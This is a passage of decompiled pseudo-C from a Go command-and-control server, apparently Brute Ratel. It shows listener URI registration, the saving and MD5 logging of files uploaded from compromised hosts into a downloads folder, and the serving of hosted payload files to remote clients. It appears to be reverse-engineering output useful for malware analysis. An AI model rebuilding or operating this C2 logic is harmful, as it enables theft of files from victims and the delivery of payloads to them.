    {
      v80 = (void *)v79[1];
      *runtime.gcWriteBarrier1() = v80;
    }
    v79[1] = &unk_B2D6C8;
    v141 = runtime.convT64(v124);
    v81 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v125, "task", 4);
    *v81 = &RTYPE_int;
    if ( dword_B89DB0 != 0 )
    {
      v83 = runtime.gcWriteBarrier2();
      v82 = v141;
      *v83 = (void *)v141;
      v83[1] = (void *)v81[1];
    }
    else
    {
      v82 = v141;
    }
    v81[1] = v82;
    v148 = 0;
    v149 = 0;
    v150 = 0;
    v84 = runtime.convTstring(v134, v118);
    *(_QWORD *)&v148 = &RTYPE_string;
    *((_QWORD *)&v148 + 1) = v84;
    v85 = runtime.convTstring(v126, v169._1);
    *(_QWORD *)&v149 = &RTYPE_string;
    *((_QWORD *)&v149 + 1) = v85;
    v86 = runtime.convTstring(v153, v155);
    *(_QWORD *)&v150 = &RTYPE_string;
    *((_QWORD *)&v150 + 1) = v86;
    v174 = fmt.Sprintf("Listener URI added: %s%s by %s", 30, &v148, 3, 3);
    v124 = v174._1;
    v140 = (uint8 *)v174._0;
    `p_struct { F uintptr; .autotmp_84 string }` = (`struct { F uintptr; .autotmp_84 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_84 string }`);
    `p_struct { F uintptr; .autotmp_84 string }`->.F = (uintptr)main.br_addlisteneruri.func7;
    `p_struct { F uintptr; .autotmp_84 string }`->.autotmp_84.len = v124;
    if ( dword_B89DB0 != 0 )
    {
      v88 = runtime.gcWriteBarrier1();
      v87 = v140;
      *v88 = v140;
    }
    else
    {
      v87 = v140;
    }
    `p_struct { F uintptr; .autotmp_84 string }`->.autotmp_84.str = v87;
    runtime.newproc(`p_struct { F uintptr; .autotmp_84 string }`);
    main.write_websocket(v143, v125);
    v89 = runtime.newproc(off_8956D8);
    return (*v151)(v89);
  }
}


/* ---- main.br_addlisteneruri.func1  @ ./brute_listener_api.go:2932  ---- */
// main.br_addlisteneruri.func1
__int64 __golang main.br_addlisteneruri.func1(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Cannot host files on a DNS server", 33);
}


/* ---- main.br_addlisteneruri.func2  @ ./brute_listener_api.go:2997  ---- */


/* ---- main.br_addlisteneruri.func3  @ ./brute_listener_api.go:3004  ---- */


/* ---- main.br_addlisteneruri.func4  @ ./brute_listener_api.go:3010  ---- */


/* ---- main.br_addlisteneruri.func5  @ ./brute_listener_api.go:3013  ---- */


/* ---- main.br_addlisteneruri.func6  @ ./brute_listener_api.go:3029  ---- */
// main.br_addlisteneruri.func6
__int64 __golang main.br_addlisteneruri.func6(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Error writing file. File was 0 bytes", 36);
}


/* ---- main.br_addlisteneruri.func7  @ ./brute_listener_api.go:3041  ---- */


/* ---- main.write_download_buffer  @ ./brute_listener_api.go:3049  ---- */
// main.write_download_buffer
__int64 __golang main.write_download_buffer(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        __int64 a4,
        __int64 a5,
        __int64 a6,
        void *a7,
        void *a8,
        __int64 a9,
        __int64 a10,
        __int64 a11)
{
  __int64 v11; // r14
  __int64 v12; // rax
  uint8 *v13; // rcx
  __int64 v14; // rax
  __int64 v15; // rbx
  __int64 v16; // rax
  __int64 v17; // rax
  __int64 v18; // rdx
  __int64 v19; // r12
  __int64 v20; // rbx
  __int64 v21; // rcx
  void **v22; // rax
  void *v23; // rdx
  void **v24; // r11
  unsigned __int32 v25; // r8d
  __int64 v26; // rax
  __int64 v27; // rbx
  __int64 v28; // rcx
  __int64 v29; // rax
  __int64 v30; // rbx
  void **v31; // r11
  __int64 v33; // rax
  uint8 *v34; // rcx
  void **v35; // r11
  __int64 v36; // rax
  __int64 v37; // rax
  __int64 v38; // rcx
  __int64 v39; // rdi
  __int64 v40; // rsi
  __int64 v41; // rax
  __int64 v42; // rax
  __int64 v43; // rax
  __int64 v44; // rbx
  __int64 v45; // rax
  __int64 v46; // rbx
  __int64 v47; // [rsp+80h] [rbp-140h] BYREF
  __int64 v48; // [rsp+88h] [rbp-138h]
  __int64 v49; // [rsp+90h] [rbp-130h]
  signed __int64 v50; // [rsp+98h] [rbp-128h]
  signed __int64 v51; // [rsp+A0h] [rbp-120h]
  __int64 v52; // [rsp+A8h] [rbp-118h]
  _QWORD_x2 v53; // [rsp+B0h] [rbp-110h] BYREF
  char v54[32]; // [rsp+C0h] [rbp-100h] BYREF
  char v55[32]; // [rsp+E0h] [rbp-E0h] BYREF
  __int64 v56; // [rsp+100h] [rbp-C0h]
  __int64 v57; // [rsp+108h] [rbp-B8h]
  void *data; // [rsp+110h] [rbp-B0h]
  __int64 v59; // [rsp+118h] [rbp-A8h]
  __int64 v60; // [rsp+120h] [rbp-A0h]
  __int64 v61; // [rsp+128h] [rbp-98h]
  uint8 *v62; // [rsp+130h] [rbp-90h]
  uint8 *v63; // [rsp+138h] [rbp-88h]
  __int128 v64; // [rsp+140h] [rbp-80h] BYREF
  _QWORD v65[2]; // [rsp+150h] [rbp-70h] BYREF
  __int128 v66; // [rsp+160h] [rbp-60h] BYREF
  __int128 v67; // [rsp+170h] [rbp-50h]
  __int128 v68; // [rsp+180h] [rbp-40h] BYREF
  __int128 v69; // [rsp+190h] [rbp-30h]
  __int128 v70; // [rsp+1A0h] [rbp-20h]
  __int64 (__golang **v71)(__int64); // [rsp+1B0h] [rbp-10h]
  int v72; // [rsp+1D8h] [rbp+18h]
  __int64 v73; // [rsp+1D8h] [rbp+18h]
  int v74; // [rsp+1E0h] [rbp+20h]
  __int64 v75; // [rsp+1E0h] [rbp+20h]
  __int64 v76; // [rsp+1E8h] [rbp+28h]
  __int64 v77; // [rsp+1E8h] [rbp+28h]
  __int64 v78; // [rsp+1F0h] [rbp+30h]
  __int64 v79; // [rsp+1F0h] [rbp+30h]
  __int64 v80; // [rsp+1F8h] [rbp+38h]
  __int64 v81; // [rsp+1F8h] [rbp+38h]
  __int64 v82; // [rsp+200h] [rbp+40h]
  __int64 v83; // [rsp+200h] [rbp+40h]
  void *v84; // [rsp+208h] [rbp+48h]
  void *v85; // [rsp+208h] [rbp+48h]
  void *v86; // [rsp+210h] [rbp+50h]
  void *v87; // [rsp+210h] [rbp+50h]
  `struct { F uintptr; .autotmp_58 string }` *`p_struct { F uintptr; .autotmp_58 string }`; // 0:rax.8
  `struct { F uintptr; .autotmp_64 string }` *`p_struct { F uintptr; .autotmp_64 string }`; // 0:rax.8
  _2__QWORDs v90; // 0:kr00_16.16
  _2__QWORDs v91; // 0:kr10_16.16
  _2__QWORDs v92; // 0:kr40_16.16
  _2__QWORDs v93; // 0:kr50_16.16
  _2__QWORDs v94; // 0:krE0_16.16
  _2__QWORDs v95; // 0:krF0_16.16
  _2__QWORDs v96; // 0:kr120_16.16
  _2__QWORDs v97; // 0:kr140_16.16
  _2__QWORDs v98; // 0:kr150_16.16
  _2__QWORDs v99; // 0:kr180_16.16
  _2__QWORDs v100; // 0:kr190_16.16
  error v101; // 0:kr1A8_16.16
  _2__QWORDs v102; // 0:kr1C0_16.16
  _2__QWORDs v103; // 0:kr1D0_16.16
  _2__QWORDs v104; // 0:kr200_16.16
  _3__QWORDs v105; // 0:krA0_24.24
  _3__QWORDs v106; // 0:kr100_24.24
  _4__QWORDs v107; // 0:kr20_32.32
  _4__QWORDs v108; // 0:kr60_32.32
  _4__QWORDs v109; // 0:krC0_32.32
  _4__QWORDs v110; // 0:kr160_32.32
  _4__QWORDs v111; // 0:kr1E0_32.32
  _5__QWORDs File; // 0:kr220_40.40
  `[]uint8` v113; // 0:rbx.8,8:rcx.8,16:rdi.8

  while ( (unsigned __int64)&v47 <= *(_QWORD *)(v11 + 16) )
  {
    v73 = a1;
    v75 = a2;
    v77 = a3;
    v79 = a4;
    v81 = a5;
    v83 = a6;
    v85 = a7;
    v87 = a8;
    runtime.morestack_noctxt(a1);
    a1 = v73;
    a2 = v75;
    a3 = v77;
    a4 = v79;
    a5 = v81;
    a6 = v83;
    a7 = v85;
    a8 = v87;
  }
  v71 = nullptr;
  v78 = a4;
  v76 = a3;
  v82 = a6;
  v80 = a5;
  v72 = a1;
  v86 = a8;
  v84 = a7;
  v74 = a2;
  v90 = strconv.Atoi(a7, a8);
  if ( v90._1 != 0 )
  {
    v64 = 0;
    v12 = runtime.convT64(v90._0);
    *(_QWORD *)&v64 = &RTYPE_int;
    *((_QWORD *)&v64 + 1) = v12;
    v91 = fmt.Sprintf("Error parsing file size: %d", 27, &v64, 1, 1);
    v52 = v91._1;
    v63 = (uint8 *)v91._0;
    `p_struct { F uintptr; .autotmp_58 string }` = (`struct { F uintptr; .autotmp_58 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_58 string }`);
    `p_struct { F uintptr; .autotmp_58 string }`->.F = (uintptr)main.write_download_buffer.func1;
    `p_struct { F uintptr; .autotmp_58 string }`->.autotmp_58.len = v52;
    if ( dword_B89DB0 == 0 )
    {
      v13 = v63;
LABEL_45:
      `p_struct { F uintptr; .autotmp_58 string }`->.autotmp_58.str = v13;
      return runtime.newproc(`p_struct { F uintptr; .autotmp_58 string }`);
    }
    goto LABEL_44;
  }
  v107 = `encoding/base64.(*Encoding).DecodeString`(qword_B59300, v80, v82);
  if ( v107._3 != 0 )
  {
    v64 = 0;
    v14 = runtime.convTstring(v80, v82);
    *(_QWORD *)&v64 = &RTYPE_string;
    *((_QWORD *)&v64 + 1) = v14;
    v92 = fmt.Sprintf("Error parsing response: %s", 26, &v64, 1, 1);
    v52 = v92._1;
    v63 = (uint8 *)v92._0;
    `p_struct { F uintptr; .autotmp_58 string }` = (`struct { F uintptr; .autotmp_58 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_59 string }`);
    `p_struct { F uintptr; .autotmp_58 string }`->.F = (uintptr)main.write_download_buffer.func2;
    `p_struct { F uintptr; .autotmp_58 string }`->.autotmp_58.len = v52;
    if ( dword_B89DB0 == 0 )
    {
      v13 = v63;
      goto LABEL_45;
    }
LABEL_44:
    v31 = runtime.gcWriteBarrier1();
    v13 = v63;
    *v31 = v63;
    goto LABEL_45;
  }
  v49 = v107._1;
  v61 = v107._0;
  v93 = runtime.slicebytetostring(v55, v107._0, v107._1);
  v108 = `encoding/base64.(*Encoding).DecodeString`(qword_B59300, v93._0, v93._1);
  if ( v108._3 != 0 )
  {
    v15 = v49;
    v16 = v61;
  }
  else if ( main.DecodeUTF16(v108._0, v108._1, v108._2)._2 != 0 )
  {
    v15 = v49;
    v16 = v61;
  }
  else
  {
    v105 = runtime.stringtoslicebyte(v54);
    v16 = v105._0;
    v15 = v105._1;
  }
  v61 = v16;
  v49 = v15;
  v109 = `encoding/base64.(*Encoding).DecodeString`(qword_B59300, v76, v78);
  if ( v109._3 != 0 )
  {
    v64 = 0;
    v17 = runtime.convTstring(v76, v78);
    *(_QWORD *)&v64 = &RTYPE_string;
    *((_QWORD *)&v64 + 1) = v17;
    v94 = fmt.Sprintf("Error parsing response: %s", 26, &v64, 1, 1);
    v52 = v94._1;
    v63 = (uint8 *)v94._0;
    `p_struct { F uintptr; .autotmp_58 string }` = (`struct { F uintptr; .autotmp_58 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_60 string }`);
    `p_struct { F uintptr; .autotmp_58 string }`->.F = (uintptr)main.write_download_buffer.func3;
    `p_struct { F uintptr; .autotmp_58 string }`->.autotmp_58.len = v52;
    if ( dword_B89DB0 == 0 )
    {
      v13 = v63;
      goto LABEL_45;
    }
    goto LABEL_44;
  }
  v62 = (uint8 *)v109._0;
  v50 = v109._1;
  v51 = v109._2;
  v95 = runtime.slicebytetostring(0, v61, v49);
  v56 = v95._0;
  v106 = strings.genSplit(v95._0, v95._1, &unk_910A90, 1, 0, -1);
  if ( (__int64)v106._1 <= 1 )
  {
    v20 = v95._1;
    v19 = v56;
  }
  else
  {
    v18 = 16 * (v106._1 - 1LL);
    v19 = *(_QWORD *)(v106._0 + v18);
    v20 = *(_QWORD *)(v106._0 + v18 + 8);
  }
  v96 = runtime.concatstring5(
          0,
          v72,
          v74,
          (unsigned int)&unk_90F028,
          1,
          a10,
          a11,
          (unsigned int)&unk_90F028,
          1,
          v19,
          v20);
  v46 = v96._1;
  v57 = v96._0;
  v21 = v96._0;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
  {
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v21 = v57;
    v46 = v96._1;
  }
  if ( qword_B590B8 != 0 )
  {
    if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]string`, qword_B590B8, v21, v46)._1 == 0 )
    {
      v22 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]string`, qword_B590B8, v57, v96._1);
      v22[1] = v86;
      if ( dword_B89DB0 != 0 )
      {
        v24 = runtime.gcWriteBarrier2();
        v23 = v84;
        *v24 = v84;
        v24[1] = *v22;
      }
      else
      {
        v23 = v84;
      }
      *v22 = v23;
    }
    v21 = v57;
    v46 = v96._1;
  }
  v25 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( v25 != 0 )
  {
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v25);
    v21 = v57;
    v46 = v96._1;
  }
  v97 = runtime.concatstring2(0, "downloads/", 10, v21, v46);
  v60 = v97._0;
  v48 = v97._1;
  v110 = os.Stat("downloads/", 10);
  if ( (unsigned __int8)os.underlyingErrorIs(v110._2, v110._3, qword_B59870, qword_B59878) != 0 )
  {
    v26 = os.MkdirAll("downloads/", 10, 511);
    if ( v26 != 0 )
    {
      v64 = 0;
      *(_QWORD *)&v64 = *(_QWORD *)(v26 + 8);
      *((_QWORD *)&v64 + 1) = v27;
      v98 = fmt.Sprintf("Error writing downloads directory: %v", 37, &v64, 1, 1);
      v52 = v98._1;
      v63 = (uint8 *)v98._0;
      `p_struct { F uintptr; .autotmp_58 string }` = (`struct { F uintptr; .autotmp_58 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_61 string }`);
      `p_struct { F uintptr; .autotmp_58 string }`->.F = (uintptr)main.write_download_buffer.func4;
      `p_struct { F uintptr; .autotmp_58 string }`->.autotmp_58.len = v52;
      if ( dword_B89DB0 == 0 )
      {
        v13 = v63;
        goto LABEL_45;
      }
      goto LABEL_44;
    }
  }
  v99 = os.OpenFile(v60, v48, 1090, 511);
  if ( v99._1 != 0 )
  {
    v59 = v28;
    v47 = v99._1;
    v66 = 0;
    v67 = 0;
    v29 = runtime.convTstring(v60, v48);
    *(_QWORD *)&v66 = &RTYPE_string;
    *((_QWORD *)&v66 + 1) = v29;
    if ( v47 != 0 )
      v30 = *(_QWORD *)(v47 + 8);
    else
      v30 = 0;
    *(_QWORD *)&v67 = v30;
    *((_QWORD *)&v67 + 1) = v59;
    v100 = fmt.Sprintf("Error opening file: %s: %v", 26, &v66, 2, 2);
    v52 = v100._1;
    v63 = (uint8 *)v100._0;
    `p_struct { F uintptr; .autotmp_58 string }` = (`struct { F uintptr; .autotmp_58 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_62 string }`);
    `p_struct { F uintptr; .autotmp_58 string }`->.F = (uintptr)main.write_download_buffer.func5;
    `p_struct { F uintptr; .autotmp_58 string }`->.autotmp_58.len = v52;
    if ( dword_B89DB0 == 0 )
    {
      v13 = v63;
      goto LABEL_45;
    }
    goto LABEL_44;
  }
  v65[0] = main.write_download_buffer.func6;
  v65[1] = v99._0;
  v71 = (__int64 (__golang **)(__int64))v65;
  v113.array = v62;
  v113.len = v50;
  v113.cap = v51;
  v101 = `os.(*File).Write`((`*os.File`)v99._0, v113)._1;
  if ( v101.tab != nullptr )
  {
    data = v101.data;
    v66 = 0;
    v67 = 0;
    v33 = runtime.convTstring(v60, v48);
    *(_QWORD *)&v66 = &RTYPE_string;
    *((_QWORD *)&v66 + 1) = v33;
    *(_QWORD *)&v67 = *((_QWORD *)v101.tab + 1);
    *((_QWORD *)&v67 + 1) = data;
    v102 = fmt.Sprintf("Error writing file: %s: %v", 26, &v66, 2, 2);
    v52 = v102._1;
    v63 = (uint8 *)v102._0;
    `p_struct { F uintptr; .autotmp_64 string }` = (`struct { F uintptr; .autotmp_64 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_64 string }`);
    `p_struct { F uintptr; .autotmp_64 string }`->.F = (uintptr)main.write_download_buffer.func7;
    `p_struct { F uintptr; .autotmp_64 string }`->.autotmp_64.len = v52;
    if ( dword_B89DB0 == 0 )
    {
      v34 = v63;
LABEL_50:
      `p_struct { F uintptr; .autotmp_64 string }`->.autotmp_64.str = v34;
      v36 = runtime.newproc(`p_struct { F uintptr; .autotmp_64 string }`);
      return (*v71)(v36);
    }
LABEL_49:
    v35 = runtime.gcWriteBarrier1();
    v34 = v63;
    *v35 = v63;
    goto LABEL_50;
  }
  v111 = os.Stat(v60, v48);
  if ( v111._2 != 0 )
  {
    v59 = v111._3;
    v47 = v111._2;
    v66 = 0;
    v67 = 0;
    v37 = runtime.convTstring(v60, v48);
    *(_QWORD *)&v66 = &RTYPE_string;
    *((_QWORD *)&v66 + 1) = v37;
    v38 = v47;
    if ( v47 != 0 )
      v38 = *(_QWORD *)(v47 + 8);
    *(_QWORD *)&v67 = v38;
    *((_QWORD *)&v67 + 1) = v59;
    v103 = fmt.Sprintf("Error reading file size %s: %v", 30, &v66, 2, 2);
    v52 = v103._1;
    v63 = (uint8 *)v103._0;
    `p_struct { F uintptr; .autotmp_64 string }` = (`struct { F uintptr; .autotmp_64 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_65 string }`);
    `p_struct { F uintptr; .autotmp_64 string }`->.F = (uintptr)main.write_download_buffer.func8;
    `p_struct { F uintptr; .autotmp_64 string }`->.autotmp_64.len = v52;
    if ( dword_B89DB0 == 0 )
    {
      v34 = v63;
      goto LABEL_50;
    }
    goto LABEL_49;
  }
  if ( (*(__int64 (__golang **)(_QWORD))(v111._0 + 56LL))(v111._1) == v90._0 )
  {
    File = os.ReadFile(v60, v48, v90._0, v39, v40);
    v53 = `crypto/md5.Sum`(File._0, File._1, File._2);
    v68 = 0;
    v69 = 0;
    v70 = 0;
    v41 = runtime.convTstring(a10, a11);
    *(_QWORD *)&v68 = &RTYPE_string;
    *((_QWORD *)&v68 + 1) = v41;
    v42 = runtime.convTstring(v57, v96._1);
    *(_QWORD *)&v69 = &RTYPE_string;
    *((_QWORD *)&v69 + 1) = v42;
    v43 = runtime.convTnoptr(&`RTYPE_[16]uint8`, &v53);
    *(_QWORD *)&v70 = &`RTYPE_[16]uint8`;
    *((_QWORD *)&v70 + 1) = v43;
    v104 = fmt.Sprintf("Host: %s | File: %s | MD5: %x", 29, &v68, 3, 3);
    main.updwload_logger(v104._0, v104._1, "download.log", 12);
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    runtime.mapdelete_faststr(&`RTYPE_map[string]string`, qword_B590B8, v57, v96._1);
    v44 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v44 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v44);
  }
  v45 = main.broadcast_downloads(0);
  return (*v71)(v45);
}


/* ---- main.write_download_buffer.func1  @ ./brute_listener_api.go:3052  ---- */


/* ---- main.write_download_buffer.func2  @ ./brute_listener_api.go:3058  ---- */


/* ---- main.write_download_buffer.func3  @ ./brute_listener_api.go:3071  ---- */


/* ---- main.write_download_buffer.func4  @ ./brute_listener_api.go:3101  ---- */


/* ---- main.write_download_buffer.func5  @ ./brute_listener_api.go:3108  ---- */


/* ---- main.write_download_buffer.func6  @ ./brute_listener_api.go:3111  ---- */


/* ---- main.write_download_buffer.func7  @ ./brute_listener_api.go:3114  ---- */


/* ---- main.write_download_buffer.func8  @ ./brute_listener_api.go:3120  ---- */


/* ---- main.(*c2_arghandler).serve_hosted_file  @ ./brute_listener_api.go:3136  ---- */
// main.(*c2_arghandler).serve_hosted_file
void __golang `main.(*c2_arghandler).serve_hosted_file`(
        `*main.c2_arghandler` a1,
        `net/http.ResponseWriter` a2,
        `*net/http.Request` a3)
{
  __int64 v3; // r14
  __int64 v4; // rdx
  uint8 *v5; // rdx
  __int64 v6; // rsi
  uint8 **v7; // rax
  unsigned __int32 v8; // r8d
  bool v9; // zf
  __int64 v10; // rcx
  __int64 v11; // rax
  uint8 *v12; // rcx
  void **v13; // r11
  __int64 v14; // rax
  uint8 *v15; // rcx
  void **v16; // r11
  __int64 v17; // rax
  __int64 v18; // rax
  uint8 *v19; // rcx
  void **v20; // r11
  uint8 *v21; // rdx
  void **v22; // r11
  void **v23; // rax
  string *v24; // rdx
  void **v25; // r11
  __int64 v26; // rax
  uint8 *v27; // rcx
  void **v28; // r11
  char v29; // bl
  char v30; // [rsp+0h] [rbp-EAh]
  __int64 v31; // [rsp+Ah] [rbp-E0h]
  char v32[16]; // [rsp+3Ah] [rbp-B0h] BYREF
  char v33; // [rsp+4Ah] [rbp-A0h] BYREF
  __int64 v34; // [rsp+5Ah] [rbp-90h]
  uint8 *v35; // [rsp+62h] [rbp-88h]
  __int64 v36; // [rsp+6Ah] [rbp-80h]
  __int64 v37; // [rsp+72h] [rbp-78h]
  __int64 v38; // [rsp+7Ah] [rbp-70h]
  __int64 v39; // [rsp+82h] [rbp-68h]
  string *v40; // [rsp+8Ah] [rbp-60h]
  uint8 *v41; // [rsp+92h] [rbp-58h]
  _QWORD v42[2]; // [rsp+9Ah] [rbp-50h] BYREF
  __int128 v43; // [rsp+AAh] [rbp-40h] BYREF
  __int128 v44; // [rsp+BAh] [rbp-30h] BYREF
  __int128 v45; // [rsp+CAh] [rbp-20h]
  void (**v46)(void); // [rsp+DAh] [rbp-10h]
  main.c2_arghandler *v47; // [rsp+F2h] [rbp+8h]
  `*net/http.Request` v48; // [rsp+10Ah] [rbp+20h]
  `net/http.Request` *v49; // [rsp+10Ah] [rbp+20h]
  `struct { F uintptr; .autotmp_38 string }` *`p_struct { F uintptr; .autotmp_38 string }`; // 0:rax.8
  `struct { F uintptr; .autotmp_40 string }` *`p_struct { F uintptr; .autotmp_40 string }`; // 0:rax.8
  `struct { F uintptr; .autotmp_41 string }` *`p_struct { F uintptr; .autotmp_41 string }`; // 0:rax.8
  `[1]string` *`p_[1]string`; // 0:rax.8
  `struct { F uintptr; .autotmp_42 string }` *`p_struct { F uintptr; .autotmp_42 string }`; // 0:rax.8
  `net/http.ResponseWriter` v55; // 0:^130.16
  `net/http.ResponseWriter` v56; // 0:^130.16
  _2__QWORDs v57; // 0:kr00_16.16
  _2__QWORDs v58; // 0:kr10_16.16
  _2__QWORDs v59; // 0:kr50_16.16
  _2__QWORDs v60; // 0:kr60_16.16
  _2__QWORDs v61; // 0:kr70_16.16
  _2__QWORDs v62; // 0:krA0_16.16
  _2__QWORDs v63; // 0:krB0_16.16
  _2__QWORDs v64; // 0:krC0_16.16
  _2__QWORDs v65; // 0:krD0_16.16
  _3__QWORDs v66; // 0:kr20_24.24
  _3__QWORDs v67; // 0:krE0_24.24
  _4__QWORDs All; // 0:kr80_32.32

  while ( (unsigned __int64)&v33 <= *(_QWORD *)(v3 + 16) )
  {
    v47 = a1;
    v56 = a2;
    v49 = a3;
    runtime.morestack_noctxt(a1);
    a1 = v47;
    a2 = v56;
    a3 = v49;
  }
  v46 = nullptr;
  v48 = a3;
  v55 = a2;
  v57 = runtime.concatstring2(v32, a1->this_c2_id.str, a1->this_c2_id.len, a3->RequestURI.str, a3->RequestURI.len);
  v36 = v57._0;
  v66 = strings.genSplit(v48->RequestURI.str, v48->RequestURI.len, L"/", 1, 0, -1);
  v4 = v66._1 - 1LL;
  if ( v66._1 == 0 )
    runtime.panicIndex(v4, 0, 0);
  v58 = runtime.concatstring2(0, "hosted/", 7, *(_QWORD *)(v66._0 + 16 * v4), *(_QWORD *)(v66._0 + 16 * v4 + 8));
  v39 = v58._0;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v29 = runtime.mapaccess2_faststr(&`RTYPE_map[string]string`, qword_B591B0, v36, v57._1)._1;
  v30 = v29;
  if ( v29 != 0 )
  {
    v7 = (uint8 **)runtime.mapaccess1_faststr(&`RTYPE_map[string]string`, qword_B591B0, v36, v57._1);
    v5 = *v7;
    v6 = (__int64)v7[1];
    v29 = v30;
  }
  else
  {
    v5 = nullptr;
    v6 = 0;
  }
  v31 = v6;
  v35 = v5;
  v8 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( v8 != 0 )
  {
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v8);
    v9 = v30 == 0;
  }
  else
  {
    v9 = v29 == 0;
  }
  if ( v9 )
  {
    main.returnError((__int64)v55.tab, (__int64)v55.data);
  }
  else
  {
    v59 = os.OpenFile(v39, v58._1, 0, 0);
    if ( v59._1 != 0 )
    {
      v34 = v10;
      v44 = 0;
      v45 = 0;
      v11 = runtime.convTstring(v39, v58._1);
      *(_QWORD *)&v44 = &RTYPE_string;
      *((_QWORD *)&v44 + 1) = v11;
      *(_QWORD *)&v45 = *(_QWORD *)(v59._1 + 8LL);
      *((_QWORD *)&v45 + 1) = v34;
      v60 = fmt.Sprintf("Error serving file %s: %v", 25, &v44, 2, 2);
      v41 = (uint8 *)v60._0;
      `p_struct { F uintptr; .autotmp_38 string }` = (`struct { F uintptr; .autotmp_38 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_38 string }`);
      `p_struct { F uintptr; .autotmp_38 string }`->.F = (uintptr)`main.(*c2_arghandler).serve_hosted_file.func1`;
      `p_struct { F uintptr; .autotmp_38 string }`->.autotmp_38.len = v60._1;
      if ( dword_B89DB0 != 0 )
      {
        v13 = runtime.gcWriteBarrier1();
        v12 = v41;
        *v13 = v41;
      }
      else
      {
        v12 = v41;
      }
      `p_struct { F uintptr; .autotmp_38 string }`->.autotmp_38.str = v12;
      runtime.newproc(`p_struct { F uintptr; .autotmp_38 string }`);
      main.returnError((__int64)v55.tab, (__int64)v55.data);
    }
    else
    {
      v42[0] = `main.(*c2_arghandler).serve_hosted_file.func2`;
      v42[1] = v59._0;
      v46 = (void (**)(void))v42;
      All = io.ReadAll(`go.itab.*os.File,*io.Reader`, v59._0);
      if ( All._3 != 0 )
      {
        v43 = 0;
        v14 = runtime.convTstring(v39, v58._1);
        *(_QWORD *)&v43 = &RTYPE_string;
        *((_QWORD *)&v43 + 1) = v14;
        v61 = fmt.Sprintf("Error reading hosted file: %s", 29, &v43, 1, 1);
        v41 = (uint8 *)v61._0;
        `p_struct { F uintptr; .autotmp_40 string }` = (`struct { F uintptr; .autotmp_40 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_40 string }`);
        `p_struct { F uintptr; .autotmp_40 string }`->.F = (uintptr)`main.(*c2_arghandler).serve_hosted_file.func3`;
        `p_struct { F uintptr; .autotmp_40 string }`->.autotmp_40.len = v61._1;
        if ( dword_B89DB0 != 0 )
        {
          v16 = runtime.gcWriteBarrier1();
          v15 = v41;
          *v16 = v41;
        }
        else
        {
          v15 = v41;
        }
        `p_struct { F uintptr; .autotmp_40 string }`->.autotmp_40.str = v15;
        runtime.newproc(`p_struct { F uintptr; .autotmp_40 string }`);
        main.returnError((__int64)v55.tab, (__int64)v55.data);
      }
      else
      {
        v38 = All._0;
        v44 = 0;
        v45 = 0;
        v17 = runtime.convTstring(v39, v58._1);
        *(_QWORD *)&v44 = &RTYPE_string;
        *((_QWORD *)&v44 + 1) = v17;
        v18 = runtime.convTstring(v48->RemoteAddr.str, v48->RemoteAddr.len);
        *(_QWORD *)&v45 = &RTYPE_string;
        *((_QWORD *)&v45 + 1) = v18;
        v62 = fmt.Sprintf("Serving %s to %s", 16, &v44, 2, 2);
        v41 = (uint8 *)v62._0;
        `p_struct { F uintptr; .autotmp_41 string }` = (`struct { F uintptr; .autotmp_41 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_41 string }`);
        `p_struct { F uintptr; .autotmp_41 string }`->.F = (uintptr)`main.(*c2_arghandler).serve_hosted_file.func4`;
        `p_struct { F uintptr; .autotmp_41 string }`->.autotmp_41.len = v62._1;
        if ( dword_B89DB0 != 0 )
        {
          v20 = runtime.gcWriteBarrier1();
          v19 = v41;
          *v20 = v41;
        }
        else
        {
          v19 = v41;
        }
        `p_struct { F uintptr; .autotmp_41 string }`->.autotmp_41.str = v19;
        runtime.newproc(`p_struct { F uintptr; .autotmp_41 string }`);
